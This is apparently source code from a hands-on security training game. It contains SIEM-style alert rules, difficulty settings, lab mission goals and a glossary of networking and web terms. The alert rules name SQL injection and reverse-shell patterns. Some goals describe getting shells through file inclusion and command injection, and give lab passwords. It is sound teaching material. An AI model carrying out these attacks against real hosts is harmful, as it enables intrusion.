    { name: "Port scan", q: "type:scan", sev: "low", tip: "Someone is mapping the host. Note the address and watch what it does next." },
    { name: "Web path guessing", q: "source:web status:404 | count by ip > 12 in 60s", sev: "med", tip: "A tool is looking for hidden pages." },
    { name: "SQL injection attempt", q: 'source:web "union select"', sev: "high", tip: "Database text inside a web address. Check whether the server answered 200." },
    { name: "Command run by the web server", q: "type:webcmd", sev: "crit", tip: "The website started a shell command. Treat the host as compromised." },
    { name: "Reverse shell", q: "type:revshell", sev: "crit", tip: "A shell on this host is connected to an outside machine. Find it with ss -tnp and kill it." },
    { name: "Privilege escalation", q: "type:privesc", sev: "crit", tip: "A normal user became root." },
    { name: "Login after failures", q: "type:ssh_ok ip:203.0.113.*", sev: "crit", tip: "An outside address logged in. Close the session and change that password." },
    { name: "New user created", q: "type:useradd", sev: "high", tip: "Attackers add accounts to get back in later." },
    { name: "Files renamed in bulk", q: "type:encrypt | count by host > 2 in 60s", sev: "crit", tip: "Looks like ransomware. Cut the source off the network first." }
  ].map((r) => ({ on: true, ...r }));

  // src/missions/difficulty.js
  var LEVELS = [
    { id: "beginner", name: "Beginner", line: "One step at a time, with the how-to already open." },
    { id: "standard", name: "Standard", line: "All steps listed. Open a hint when you want one." },
    { id: "expert", name: "Expert", line: "Only the goal. No steps, no hints." }
  ];
  var rank = (id) => LEVELS.findIndex((l2) => l2.id === id);
  var levelName = (id) => LEVELS[rank(id)]?.name || "";
  var store = () => globalThis.localStorage;
  var readMap = () => {
    try {
      return JSON.parse(store()?.getItem("bp-levels") || "{}") || {};
    } catch {
      return {};
    }
  };
  function getLevel() {
    const v = store()?.getItem("bp-difficulty");
    return rank(v) >= 0 ? v : "standard";
  }
  function setLevel(id) {
    if (rank(id) < 0) return;
    store()?.setItem("bp-difficulty", id);
    globalThis.dispatchEvent?.(new CustomEvent("bp-difficulty", { detail: id }));
  }
  var bestLevel = (id) => readMap()[id] || null;
  function recordLevel(id, level) {
    const m2 = readMap();
    const first = !m2[id] || rank(level) > rank(m2[id]);
    if (first) {
      m2[id] = level;
      store()?.setItem("bp-levels", JSON.stringify(m2));
    }
    return first;
  }
  var GOALS = {
    "term-1": { goal: "A flag is hidden somewhere in your home folder. Find it and submit it." },
    "term-2": { goal: "Work out which address hit the web server hardest in `~/access.log`, then find the flag and submit it." },
    "recon-1": { goal: "Map everything exposed in `10.10.10.0/24`, including software versions. The web shop leaks a flag. Submit it." },
    "web-sqli": { goal: "Get into the admin area of `shop.tayri.lab` with the real admin password, then submit the flag you find there." },
    "creds-1": { goal: "Get a shell on `shop.tayri.lab` as **deploy** and submit the flag from that account." },
    "privesc-1": { goal: "You have a shell as **deploy** on web01. Become root and submit the flag." },
    "def-harden": { goal: "Harden **web01** before it goes live. SSH must take keys only and never root, and the firewall must let in SSH and HTTPS and nothing else. Your account there is **ops**. The flag is in `/root/REWARD.txt`.", must: [1, 2, 3, 4] },
    "def-hunt": { goal: "Someone broke into **web01**. Find their address in the logs and block it on the host. Your account there is **ops**. The flag is in `/root/incident-reward.txt`.", must: [3] },
    "def-webfix": { goal: "Close every hole in the shop at `shop.tayri.lab` without taking it offline. Log in as **ops** with the password **TayriOps-2026**. The flag is in `/root/patched-flag.txt`.", must: [2, 4] },
    "term-perms": { goal: "Someone put a login key in your home folder with the wrong permissions. In `shared`, one file can be changed by everybody. Close it to `rw-r-----`, log in to **files01** as **backup** with the key, and submit the flag you find there.", must: [1] },
    "term-services": { goal: "Your machine is slow and its status page is down. Stop what is eating the processor, bring the page back, and submit the flag it shows.", must: [1] },
    "term-crypto": { goal: "In your home folder, `note.b64`, the `download` folder and `vault.enc` belong together. Find out which download was changed, encrypt `report.txt` into `report.enc`, open the vault and submit its flag.", must: [2] },
    "recon-dns": { goal: "Get the complete list of machines out of the DNS server for `tayri.lab`. One of them was never meant for visitors. Submit the flag it hides." },
    "def-brute": { goal: "Someone is guessing SSH passwords on **web01** (`ssh ops@web01`). Get fail2ban running with a limit of **5**, starting by itself after a reboot, and leave no password login to guess at. `labcheck` shows what is still open and gives you the flag." },
    "net-address": { goal: (m2) => `Find your own address, your gateway and its MAC address. A printer at \`${m2._near}\` and a scanner at \`${m2._far}\` answer web requests, but only one of them is on your network. Submit the flag from the other one.` },
    "net-ports": { goal: "Find every open port on `srv.tayri.lab`, not only the common ones. One of them introduces itself with a flag. Submit it." },
    "net-subnet": { goal: "The office network `192.168.40.0/24` is split into four equal parts. The wiki at `192.168.40.100` is in your part, but your machine cannot reach it. Repair your own address, open the wiki and submit the flag." },
    "net-dns": { goal: "`http://intranet.tayri.lab/` opens the wrong server, although DNS has the right address. Find out why, repair it on your machine, and submit the flag from the real intranet." },
    "net-route": { goal: "You can reach `www` (10.2.0.10) but not `vault` (10.3.0.10). Find where the journey ends and repair it. You may log in to the first router with `ssh netadmin@r1`. Submit the flag from the page on vault." },
    "net-trouble": { goal: "This machine has three network faults, one above the other. The right settings are in `~/network-card.txt`. Open `http://news.tayri.lab/` and submit the flag." },
    "pkt-handshake": { goal: "Watch the traffic between you and `10.10.10.20` while you connect to it. The web server sends a flag in a header that the page never shows. Catch it on the wire and submit it. You can open a second terminal with **Super+Enter**.", must: [4] },
    "pkt-cleartext": { goal: "In `~/cafe.pcap`, one visitor sent a password in plain text. Find it, log in to `http://shop.tayri.lab` as **nora**, and submit the flag in the note of invoice 1041." },
    "pkt-scan": { goal: "Someone scanned `10.10.10.20` and then took a file. It is all in `~/dmz.pcap`. Find the address, the port and the file, and submit the flag inside it." },
    "pkt-beacon": { goal: "One office machine in `~/office.pcap` is infected. It reports to its controller like clockwork and smuggles data out through DNS. Put the stolen data back together and submit the flag." },
    "nd-firewall": { goal: "Repair the firewall on **db01** (`ssh ops@db01`). Port 5432 is only for web01, `10.10.10.20`. Port 22 is only for the admin network, `10.10.14.0/24`. `labcheck` shows what is still open and gives you the flag." },
    "nd-segment": { goal: "Separate the networks on the router (`ssh netadmin@router`). The office `10.30.10.0/24` may open the erp page at `10.30.20.10` on port 80. Your machine, `10.30.10.5`, may use SSH to anywhere. Nothing else crosses. You can test from `ssh guest@laptop`. `labcheck` shows what is still open and gives you the flag." },
    "nd-arp": { goal: "Someone sits between you and your gateway, `10.40.0.1`, and reads along. Make your machine use the real gateway for good. The office equipment is listed in `~/inventory.csv`. `labcheck` shows what is still open and gives you the flag." },
    "web-lfi": { goal: "The shop at `shop.tayri.lab` offers its manuals through `/download?file=stove.txt`. Turn that link into a login on the server and submit the flag in `flag.txt`." },
    "web-cmdi": { goal: "The shop has a forgotten ping tool at `http://shop.tayri.lab/admin/ping`. Turn it into a shell on the server and submit the flag in `/var/www/flag.txt`. Your address is `10.10.14.5`." },
    "privesc-cron": { goal: "You are **deploy** on the web server (password `dragon2025`), without sudo. Something on this machine runs as root every few seconds. Use it to become root and submit the flag." },
    "def-ransom": { goal: "Something is locking the files on **files01** (`ssh ops@files01`) right now. Cut the source off from your console, then restore `/srv/share` from a backup in `/backup` that you have checked. `labcheck` shows what is still open and gives you the flag." },
    "def-persist": { goal: "An intruder left four ways back into **web01** (`ssh ops@web01`). Find and remove all of them, and keep your own access. `labcheck` shows what is still open and gives you the flag." }
  };
  function goalOf(m2) {
    const g = m2.goal || GOALS[m2.id]?.goal || m2.brief.split("\n\n")[0];
    return typeof g === "function" ? g(m2) : g;
  }
  function mustOf(m2) {
    return m2.must || GOALS[m2.id]?.must || [];
  }
  function progressOf(m2, level, done) {
    if (level !== "expert") {
      const left2 = m2.steps.map((_, i) => i).filter((i) => !done(i));
      return { won: !left2.length, left: left2 };
    }
    const need = [.../* @__PURE__ */ new Set([...mustOf(m2), m2.steps.length - 1])];
    const left = need.filter((i) => !done(i));
    return { won: !left.length, left, flagOnly: left.length > 0 && done(m2.steps.length - 1) };
  }
  function commandsIn(hint, MAN2) {
    const seen = /* @__PURE__ */ new Set();
    for (const m2 of String(hint || "").matchAll(/(?<=^|[|;`:(]\s*|&&\s*|\bthen:?\s+|\bsudo\s+)([a-z][a-z0-9-]*)(?=\s|$|`|,|;)/g)) if (MAN2[m2[1]]) seen.add(m2[1]);
    return [...seen];
  }

  // src/ui/difficulty.js
  function DifficultyPicker({ compact = false, get: get2 = getLevel, set = setLevel } = {}) {
    const line = h("span", { class: "dl" });
    const btns = LEVELS.map((l2) => h("button", { type: "button", role: "radio", "data-level": l2.id, title: l2.line, onclick: () => {
      set(l2.id);
      paint();
    } }, l2.name));
    const root = h("div", { class: "diff" + (compact ? " compact" : "") }, h("div", { class: "seg", role: "radiogroup", "aria-label": "Difficulty" }, ...btns), !compact && line);
    const paint = () => {
      const cur = get2();
      btns.forEach((b, i) => {
        const on = LEVELS[i].id === cur;
        b.classList.toggle("on", on);
        b.setAttribute("aria-checked", String(on));
        if (on) line.textContent = LEVELS[i].line;
      });
    };
    window.addEventListener("bp-difficulty", paint);
    paint();
    return root;
  }

  // src/glossary/terms.js
  var CATEGORIES = ["Commands", "Basics", "Networking", "Web", "Attack", "Defense", "Crypto"];
  var TERMS = [];
  var t = (id, cat, title, text, x = {}) => TERMS.push({ id, cat, title, text, names: x.names || [title], why: x.why, see: x.see || [] });
  t("terminal", "Basics", "Terminal", "A window where you control the computer by typing commands instead of clicking.", { names: ["terminal", "terminals", "command line"], see: ["shell", "prompt"] });
  t("shell", "Basics", "Shell", "The program inside the terminal that reads what you type and runs it.", { names: ["shell", "shells"], why: `To an attacker, "getting a shell" means being able to run commands on someone else's machine.`, see: ["terminal", "cmd:bash", "reverse-shell"] });
  t("prompt", "Basics", "Prompt", "The text in front of your cursor. It shows who you are, which machine you are on and which folder you are in. It ends in $ for a normal user and # for root.", { names: ["prompt"], see: ["shell", "root"] });
  t("path", "Basics", "Path", "The address of a file, such as /var/log/auth.log. A path that starts with / is counted from the top of the system. Any other path is counted from the folder you are in.", { names: ["file path", "file paths", "absolute path", "relative path"], see: ["cmd:cd", "cmd:pwd"] });
  t("home-folder", "Basics", "Home folder", "The folder where a user keeps their own files. The sign ~ is short for it.", { names: ["home folder", "home folders", "home directory"], see: ["cmd:cd", "hidden-file"] });
  t("hidden-file", "Basics", "Hidden file", "A file whose name starts with a dot. Listings leave it out unless you ask with ls -a. That keeps things tidy; it does not protect anything.", { names: ["hidden file", "hidden files", "dotfile", "dotfiles"], see: ["cmd:ls"] });
  t("flag", "Basics", "Flag", "A secret text such as FLAG{...} hidden in a challenge. Finding it proves you got in. Hand it in with submit.", { names: ["flag", "flags", "FLAG{...}"], see: ["ctf", "cmd:submit"] });
  t("ctf", "Basics", "CTF (capture the flag)", "A hacking game where you solve security puzzles to collect flags. It is a legal way to practise.", { names: ["CTF", "capture the flag"], see: ["flag"] });
  t("root", "Basics", "Root", "The all-powerful user on a Linux system. Root can read, change and delete everything.", { names: ["root"], why: "Attackers try to become root, and defenders limit who can.", see: ["cmd:sudo", "privilege-escalation", "uid"] });
  t("uid", "Basics", "UID (user number)", "The number Linux uses to identify a user. Number 0 is root, whatever name is attached to it.", { names: ["UID", "uid=0", "uid 0", "user id"], why: "A new account with UID 0 is a second root account in disguise.", see: ["root", "cmd:id"] });
  t("account", "Basics", "Account", "An identity on a system, with its own name, files and rights.", { names: ["account", "accounts", "user account"], see: ["uid", "group", "service-account"] });
  t("service-account", "Basics", "Service account", "An account made for a program instead of a person, such as www-data for a web server.", { names: ["service account", "service accounts", "www-data"], why: "It should have only the rights that program needs, so that a break-in stays small.", see: ["least-privilege", "account"] });
  t("group", "Basics", "Group", "A set of users who share the same rights to certain files or commands.", { names: ["user group", "user groups", "sudo group"], see: ["permissions", "cmd:id"] });
  t("permissions", "Basics", "File permissions", "Rules that say who may read, write or run a file. They are set separately for the owner, the group and everyone else.", { names: ["permissions", "permission", "file permissions", "world-readable", "world-writable"], why: "A private file that everyone can read is one of the most common mistakes attackers look for.", see: ["cmd:chmod", "cmd:chown", "suid"] });
  t("suid", "Basics", "SUID", "A special permission that makes a program run with the rights of its owner instead of the person who started it.", { names: ["SUID", "setuid", "SUID bit"], why: "If the owner is root and the program can be tricked, anyone can become root.", see: ["permissions", "privilege-escalation", "cmd:find"] });
  t("process", "Basics", "Process", "A program that is running right now.", { names: ["process", "processes"], see: ["pid", "cmd:ps"] });
  t("pid", "Basics", "PID (process number)", "The number the system gives each running program. You use it to stop one with kill.", { names: ["PID", "process id", "process number"], see: ["process", "cmd:kill"] });
  t("service", "Basics", "Service", "A program that runs in the background and waits to be used, such as a web server or SSH.", { names: ["service", "services", "daemon"], why: "Each service that is reachable is one more door to guard.", see: ["port", "cmd:systemctl", "attack-surface"] });
  t("config-file", "Basics", "Config file", "A text file that holds the settings of a program. Changes usually take effect only after the program restarts.", { names: ["config file", "config files", "configuration file", "settings file"], see: ["cmd:nano", "cmd:sed", "cmd:systemctl"] });
  t("log", "Basics", "Log", "A diary that a program writes about itself: who connected, what they asked for and what went wrong.", { names: ["logs", "log file", "log files", "web server log", "auth.log", "access.log"], why: "Logs are how defenders find out what an attacker did.", see: ["siem", "cmd:grep", "cmd:journalctl"] });
  t("pipe", "Basics", "Pipe ( | )", "The | sign sends the output of one command straight into the next. Small tools joined this way answer big questions.", { names: ["pipe", "pipes"], see: ["cmd:grep", "cmd:sort", "redirect-output"] });
  t("redirect-output", "Basics", "Redirecting output ( > )", "The > sign saves the output of a command to a file and replaces what was there. Two signs, >>, add to the end instead. 2>/dev/null throws error messages away.", { names: ["2>/dev/null", "/dev/null"], see: ["pipe", "cmd:tee"] });
  t("regex", "Basics", "Regular expression", 'A pattern that describes text, such as "a line starting with Failed". Tools like grep and sed use them to search.', { names: ["regex", "regular expression", "regular expressions"], see: ["cmd:grep", "cmd:sed"] });
  t("script", "Basics", "Script", "A text file full of commands that run one after another, so you do not have to type them.", { names: ["script", "scripts", "shell script"], see: ["cmd:bash", "cron"] });
  t("cron", "Basics", "Cron job", "A command that the system runs by itself on a schedule, such as a nightly backup.", { names: ["cron", "cron job", "cron jobs", "scheduled job", "scheduled jobs"], why: "If a root job runs a file that others can change, whoever changes it controls root.", see: ["cmd:crontab", "persistence"] });
  t("environment-variable", "Basics", "Environment variable", "A named value that programs can read, such as HOME for your home folder.", { names: ["environment variable", "environment variables"], see: ["cmd:env", "path-variable"] });
  t("path-variable", "Basics", "PATH", "The list of folders the shell searches when you type a command name.", { names: ["PATH"], see: ["environment-variable", "cmd:which"] });
  t("kernel", "Basics", "Kernel", "The core of the operating system. It controls the hardware and decides what every program may do.", { names: ["kernel"], see: ["cmd:uname"] });
  t("etc-passwd", "Basics", "/etc/passwd", "The list of accounts on a Linux system. Despite the name it holds no passwords today, and every user can read it.", { names: ["/etc/passwd"], see: ["etc-shadow", "account"] });
  t("etc-shadow", "Basics", "/etc/shadow", "The file where Linux keeps password hashes. Only root should be able to read it.", { names: ["/etc/shadow"], see: ["hash", "cracking", "etc-passwd"] });
  t("sudoers", "Basics", "Sudoers", "The rules that say who may run which commands as root. NOPASSWD in a rule means no password is asked for.", { names: ["sudoers", "/etc/sudoers", "NOPASSWD"], see: ["cmd:sudo", "least-privilege"] });
  t("host", "Basics", "Host", "Any machine on a network: a laptop, a server or a phone.", { names: ["host", "hosts", "live host", "live hosts"], see: ["server", "ip-address"] });
  t("server", "Basics", "Server", "A computer, or a program on it, that answers requests from others. The one asking is called the client.", { names: ["server", "servers", "web server", "file server"], see: ["service", "port"] });
  t("database", "Basics", "Database", "A program that stores information in tables and answers questions about it. MySQL is a common one.", { names: ["database", "databases", "MySQL"], see: ["sql", "sql-injection"] });
  t("hexadecimal", "Basics", "Hexadecimal", "A way of writing numbers with sixteen digits, 0 to 9 and a to f. Hashes and MAC addresses are written this way.", { names: ["hexadecimal", "hex"], see: ["cmd:xxd", "hash"] });
  t("network", "Networking", "Network", "A group of machines that can send data to each other.", { names: ["network", "networks"], see: ["lan", "subnet", "router"] });
  t("ip-address", "Networking", "IP address", "The number that identifies a machine on a network, such as 10.10.10.20. Data is delivered to it much like post to a street address.", { names: ["IP", "IPs", "IP address", "IP addresses", "IPv4"], why: "Logs record IP addresses, so they are often the first clue about who did something. They can change or be shared, so they are not proof of a person.", see: ["subnet", "private-ip", "dns"] });
  t("ipv6", "Networking", "IPv6", "The newer kind of IP address, such as 2001:db8::1. It exists because the older kind, IPv4, ran out of numbers.", { names: ["IPv6"], see: ["ip-address"] });
  t("private-ip", "Networking", "Private address", "An IP address that works only inside a local network: 10.x.x.x, 172.16.x.x to 172.31.x.x and 192.168.x.x. The internet does not carry traffic to them.", { names: ["private address", "private addresses", "private IP", "private IPs", "private range"], see: ["nat", "ip-address"] });
  t("public-ip", "Networking", "Public address", "An IP address that can be reached from anywhere on the internet.", { names: ["public address", "public addresses", "public IP", "public IPs"], see: ["private-ip", "nat"] });
  t("subnet", "Networking", "Subnet", "A slice of a network whose addresses belong together. Machines in the same subnet talk directly. To reach another one they go through a router.", { names: ["subnet", "subnets", "subnetting"], see: ["cidr", "router", "segmentation"] });
  t("cidr", "Networking", "CIDR (the /24)", "A short way to write a range of addresses. The number after the slash says how many of the 32 bits are fixed. So 10.10.10.0/24 covers 10.10.10.0 to 10.10.10.255, and a smaller number means a bigger range.", { names: ["CIDR", "prefix", "prefixes", "/29", "address range", "CIDR notation", "10.10.10.0/24", "10.10.20.0/24", "/24", "/16", "/25", "/26", "/27", "/28", "/30"], see: ["subnet", "netmask"] });
  t("netmask", "Networking", "Subnet mask", "Another way to write the size of a subnet. 255.255.255.0 means the same as /24.", { names: ["subnet mask", "netmask", "255.255.255.0"], see: ["cidr", "subnet"] });
  t("broadcast", "Networking", "Broadcast", "A message to every machine in the local network at once. The last address of a subnet is reserved for it.", { names: ["broadcast", "broadcast address"], see: ["subnet", "arp"] });
  t("port", "Networking", "Port", "A numbered door on a machine, from 1 to 65535. Each service listens at its own: web pages at 80 and 443, SSH at 22.", { names: ["port", "ports", "port number"], why: "Every open port is a way in, so close the ones you do not need.", see: ["service", "port-scan", "firewall"] });
  t("open-port", "Networking", "Open, closed and filtered", "What a scan can find at a port. Open means a program answered. Closed means the machine answered that nothing is there. Filtered means no useful answer came back, usually because of a firewall.", { names: ["open port", "open ports", "closed port", "filtered", "filtered port"], see: ["port", "port-scan", "firewall"] });
  t("protocol", "Networking", "Protocol", "An agreed set of rules for how two machines talk, like a shared language. HTTP and SSH are protocols.", { names: ["protocol", "protocols"], see: ["tcp", "http"] });
  t("packet", "Networking", "Packet", "A small piece of data travelling over a network. Anything large is cut into many packets, each marked with where it came from and where it is going.", { names: ["packet", "packets"], see: ["ip-address", "sniffing", "cmd:tcpdump"] });
  t("frame", "Networking", "Frame", "The wrapper that carries a packet across one local link, addressed with MAC addresses. Each router removes it and puts on a new one.", { names: ["Ethernet frame", "Ethernet frames", "Ethernet"], see: ["packet", "mac-address"] });
  t("tcp", "Networking", "TCP", "A way of sending data that checks everything arrived and in the right order. It is used for web pages, SSH and email.", { names: ["TCP"], see: ["handshake", "udp", "port"] });
  t("udp", "Networking", "UDP", "A way of sending data without checking that it arrived. It is fast, so it suits calls, games and DNS lookups.", { names: ["UDP"], see: ["tcp", "dns"] });
  t("tcp-ip", "Networking", "TCP/IP", "The family of protocols the internet runs on. IP finds the right machine, and TCP makes sure the data arrives complete.", { names: ["TCP/IP"], see: ["tcp", "ip-address", "osi"] });
  t("handshake", "Networking", "TCP handshake", 'The three short messages that open a TCP connection: SYN ("can we talk?"), SYN-ACK ("yes, can you hear me?") and ACK ("yes").', { names: ["handshake", "three-way handshake", "TCP handshake", "SYN", "SYN-ACK", "ACK"], why: "Port scanners send a SYN and watch the reply to learn whether a port is open.", see: ["tcp", "port-scan"] });
  t("icmp", "Networking", "ICMP", 'The protocol machines use for short status messages, such as "I am here" or "that address cannot be reached". ping uses it.', { names: ["ICMP"], see: ["cmd:ping", "ping-sweep"] });
  t("ttl", "Networking", "TTL (time to live)", "In a packet, a counter that drops by one at every router, so that lost packets do not circle forever. In DNS, how many seconds an answer may be remembered.", { names: ["TTL", "time to live"], see: ["packet", "cmd:traceroute", "dns"] });
  t("hop", "Networking", "Hop", "One step from router to router on the way to a destination.", { names: ["hop", "hops", "next hop"], see: ["cmd:traceroute", "router"] });
  t("osi", "Networking", "OSI model", "A way of describing networking as seven layers, from the cable at layer 1 to the application at layer 7. It helps you say where a problem is.", { names: ["OSI", "OSI model", "layer 2", "layer 3", "layer 4", "layer 7"], see: ["protocol", "tcp-ip"] });
  t("mac-address", "Networking", "MAC address", "The hardware address of a network card, such as 52:54:00:12:34:56. It is used only inside the local network.", { names: ["MAC", "MAC address", "MAC addresses", "hardware address"], why: "It is easy to change in software, so it is weak proof of identity.", see: ["arp", "ip-address", "switch"] });
  t("arp", "Networking", "ARP", 'How a machine finds the MAC address that goes with an IP address on the local network. It asks everyone, "who has this address?"', { names: ["ARP", "ARP table", "neighbour table", "ARP cache"], why: "Nobody checks the answers, and that is what ARP spoofing abuses.", see: ["mac-address", "arp-spoofing"] });
  t("arp-spoofing", "Networking", "ARP spoofing", "Sending false ARP answers so that other machines deliver their traffic to you.", { names: ["ARP spoofing", "ARP poisoning"], see: ["arp", "mitm", "sniffing"] });
  t("dhcp", "Networking", "DHCP", "The service that hands out IP addresses automatically when a device joins a network. It also tells the device which router and DNS server to use.", { names: ["DHCP", "DHCP lease"], see: ["ip-address", "gateway", "dns"] });
  t("dns", "Networking", "DNS", "The phone book of the internet. It turns a name such as shop.tayri.lab into an IP address.", { names: ["DNS", "name server", "name servers", "DNS server"], see: ["dns-record", "domain", "cmd:dig"] });
  t("dns-record", "Networking", "DNS record", "One entry in DNS. A gives an IPv4 address, AAAA an IPv6 address, MX the mail server, NS the name server, CNAME another name, and TXT free text.", { names: ["DNS record", "DNS records", "A record", "A records", "MX record", "MX records", "TXT record", "TXT records", "CNAME", "CNAME record", "NS record", "AAAA record", "MX"], see: ["dns", "cmd:dig"] });
  t("zone-transfer", "Networking", "Zone transfer", "A request for a complete copy of the DNS records of a domain. It is meant for backup name servers.", { names: ["zone transfer", "zone transfers", "AXFR"], why: "If anyone may ask, an attacker gets a list of every machine name in one go.", see: ["dns", "reconnaissance"] });
  t("dns-spoofing", "Networking", "DNS spoofing", "Giving a false DNS answer so that a correct name leads to the wrong machine.", { names: ["DNS spoofing", "DNS poisoning", "DNS cache poisoning"], see: ["dns", "mitm", "phishing"] });
  t("domain", "Networking", "Domain name", "A readable name for a place on a network, such as tayri.lab. shop.tayri.lab is a subdomain of it.", { names: ["domain", "domains", "domain name", "domain names", "subdomain", "subdomains"], see: ["dns", "cmd:whois"] });
  t("router", "Networking", "Router", "A device that passes packets from one network to another. The one at home connects you to the internet.", { names: ["router", "routers", "routing"], see: ["gateway", "routing-table", "switch"] });
  t("switch", "Networking", "Switch", "A device that connects machines inside one network and sends each frame only to the machine it is meant for.", { names: ["network switch", "network switches"], see: ["mac-address", "router", "vlan"] });
  t("gateway", "Networking", "Default gateway", "The router a machine uses for every address outside its own subnet. It is the way out.", { names: ["gateway", "default gateway", "default route", "default routes"], see: ["router", "routing-table"] });
  t("routing-table", "Networking", "Routing table", "The list a machine uses to decide where to send a packet next. See yours with ip r.", { names: ["routing table", "routing tables", "route", "routes"], see: ["gateway", "cmd:ip"] });
  t("network-interface", "Networking", "Network interface", "A connection point between a machine and a network, such as a cable socket or Wi-Fi. Linux names them eth0, wlan0 and so on.", { names: ["network interface", "network interfaces", "network card", "network cards", "eth0"], see: ["ip-address", "mac-address", "loopback"] });
  t("loopback", "Networking", "Localhost", 'The address 127.0.0.1, which always means "this machine itself". A service that listens only there cannot be reached from other machines.', { names: ["localhost", "loopback", "127.0.0.1"], see: ["network-interface", "service", "bind"] });
  t("bind", "Networking", "Bind address", "The address a service listens on. 127.0.0.1 means only this machine can connect, and 0.0.0.0 means it listens on every IPv4 address the machine has.", { names: ["bound to", "bind address", "0.0.0.0"], see: ["loopback", "port"] });
  t("socket", "Networking", "Socket", "One end of a network connection, made of an IP address and a port.", { names: ["socket", "sockets"], see: ["port", "cmd:ss"] });
  t("nat", "Networking", "NAT", "What a home router does so that many devices can share one public address. It rewrites the addresses on packets and remembers which reply belongs to whom.", { names: ["NAT", "port forwarding"], see: ["private-ip", "public-ip", "router"] });
  t("lan", "Networking", "LAN", "A local network: the machines in one home, office or lab.", { names: ["LAN", "local network"], see: ["wan", "network", "switch"] });
  t("wan", "Networking", "WAN", "A network that joins places far apart. The internet is the largest one.", { names: ["WAN"], see: ["lan", "router"] });
  t("vlan", "Networking", "VLAN", "A way to split one physical switch into separate networks, so that guests and servers do not share one.", { names: ["VLAN", "VLANs"], see: ["segmentation", "switch"] });
  t("segmentation", "Networking", "Network segmentation", "Dividing a network into parts with controlled crossings between them.", { names: ["segmentation", "network segmentation", "segment", "segments"], why: "An attacker who breaks into one part does not automatically reach the rest.", see: ["vlan", "dmz", "lateral-movement"] });
  t("dmz", "Networking", "DMZ", "A separate zone for machines the public may reach, such as a web server. If one is broken into, the internal network is still behind another firewall.", { names: ["DMZ"], see: ["segmentation", "firewall"] });
  t("vpn", "Networking", "VPN", "An encrypted tunnel to another network. Staff use one to reach internal systems safely from outside.", { names: ["VPN", "VPNs"], see: ["encryption", "private-ip"] });
  t("proxy", "Networking", "Proxy", "A machine that passes requests on for someone else. The other side sees the proxy instead of the real sender.", { names: ["proxy", "proxies", "reverse proxy"], see: ["nat", "vpn"] });
  t("bandwidth", "Networking", "Bandwidth", "How much data a connection can carry per second.", { names: ["bandwidth"], see: ["latency", "ddos"] });
  t("latency", "Networking", "Latency", "How long data takes to get there, measured in milliseconds. ping shows the time there and back.", { names: ["latency", "round trip", "round-trip time"], see: ["cmd:ping", "bandwidth"] });
  t("ssh-protocol", "Networking", "SSH", "The standard way to control another machine through an encrypted terminal. It normally listens on port 22.", { names: ["SSH", "OpenSSH", "Secure Shell"], why: "It is guessed at constantly on the internet, so use keys and turn off root login.", see: ["cmd:ssh", "ssh-key", "sshd-config"] });
  t("ftp", "Networking", "FTP", "An old way to move files between machines. It sends passwords without encryption, so use SFTP or scp instead.", { names: ["FTP"], see: ["cmd:scp", "plaintext"] });
  t("telnet", "Networking", "Telnet", "An old way to control another machine. Everything, passwords included, travels unencrypted, which is why SSH replaced it.", { names: ["telnet", "Telnet"], see: ["ssh-protocol", "plaintext", "sniffing"] });
  t("smb", "Networking", "SMB", "The protocol Windows uses to share files and printers, on port 445. Samba is the version for Linux.", { names: ["SMB", "Samba"], see: ["port", "ransomware"] });
  t("tcp-flags", "Networking", "TCP flags", "Small marks in a TCP packet that say what it is for: open a connection, confirm, send data, close or refuse.", { names: ["TCP flags", "TCP flag", "RST", "FIN", "reset"], see: ["handshake", "open-port", "cmd:tcpdump"] });
  t("pcap", "Networking", "Packet capture", "A recording of network traffic, saved in a file to study later. Such files usually end in .pcap.", { names: ["packet capture", "packet captures", "capture", "capture file", "pcap"], see: ["packet", "cmd:tcpdump", "cmd:tshark"] });
  t("reverse-dns", "Networking", "Reverse lookup", "Asking DNS the other way round: which name belongs to this address?", { names: ["reverse lookup", "reverse lookups", "PTR", "PTR record"], see: ["dns-record", "cmd:dig"] });
  t("hosts-file", "Networking", "/etc/hosts", "A list of names and addresses on your own machine. It is read before DNS, so an entry here wins.", { names: ["/etc/hosts", "hosts file"], see: ["dns", "cmd:getent"] });
  t("resolv-conf", "Networking", "/etc/resolv.conf", "The file that tells a Linux machine which DNS server to ask.", { names: ["/etc/resolv.conf", "resolv.conf"], see: ["dns", "cmd:dig"] });
  t("http", "Web", "HTTP", "The language browsers and web servers speak. The browser sends a request and the server sends a response. Nothing in it is encrypted.", { names: ["HTTP"], see: ["https", "http-status", "http-header"] });
  t("https", "Web", "HTTPS", "HTTP inside an encrypted connection, normally on port 443. Others on the network cannot read or change what you send. It does not prove that the site is honest.", { names: ["HTTPS"], see: ["tls", "http", "certificate"] });
  t("url", "Web", "URL", "A web address. It names the protocol, the host, the page and often some input after a question mark, as in ?category=bags.", { names: ["URL", "URLs", "web address"], see: ["parameter", "http"] });
  t("parameter", "Web", "Parameter", "A piece of input sent to a web page, such as category=bags. Anyone can change it, so the server must never trust it.", { names: ["parameter", "parameters", "query string"], see: ["url", "sql-injection", "input-validation"] });
  t("http-status", "Web", "HTTP status code", "The three-digit result of a web request. 200 is fine, 302 sends you to another page, 401 asks you to log in, 403 is forbidden, 404 is not found and 500 is an error in the server.", { names: ["status code", "status codes", "302", "401", "403", "404", "302 redirect"], see: ["http", "cmd:curl"] });
  t("http-header", "Web", "HTTP header", "Extra lines sent along with a web request or response, such as the browser type, cookies or the server software.", { names: ["HTTP header", "HTTP headers", "response headers", "request headers"], see: ["cookie", "cmd:curl"] });
  t("cookie", "Web", "Cookie", "A small piece of text a website stores in your browser and gets back with every request. A session cookie proves that you are logged in.", { names: ["cookie", "cookies", "session cookie", "session cookies"], why: "Whoever steals your session cookie can act as you without the password.", see: ["session", "xss"] });
  t("session", "Web", "Session", "The period during which a system remembers who you are after you log in.", { names: ["session", "sessions"], see: ["cookie"] });
  t("html", "Web", "HTML", "The code a web page is written in. Comments, written <!-- like this -->, do not show on the page, but anyone can read them in the source.", { names: ["HTML", "HTML comment", "page source"], see: ["escaping", "xss"] });
  t("javascript", "Web", "JavaScript", "The programming language that runs inside web pages.", { names: ["JavaScript"], see: ["xss", "html"] });
  t("api", "Web", "API", "A way for programs to ask another program for data or actions, instead of a person using a page.", { names: ["API", "APIs"], see: ["http", "parameter"] });
  t("nginx", "Web", "nginx", 'A popular web server, the software that receives web requests and sends back pages. Say it "engine x".', { names: ["nginx"], see: ["server", "http"] });
  t("robots", "Web", "robots.txt", "A public file that asks search engines to stay out of certain pages. It blocks nobody, and it can point attackers to the interesting ones.", { names: ["robots.txt"], see: ["reconnaissance", "cmd:gobuster"] });
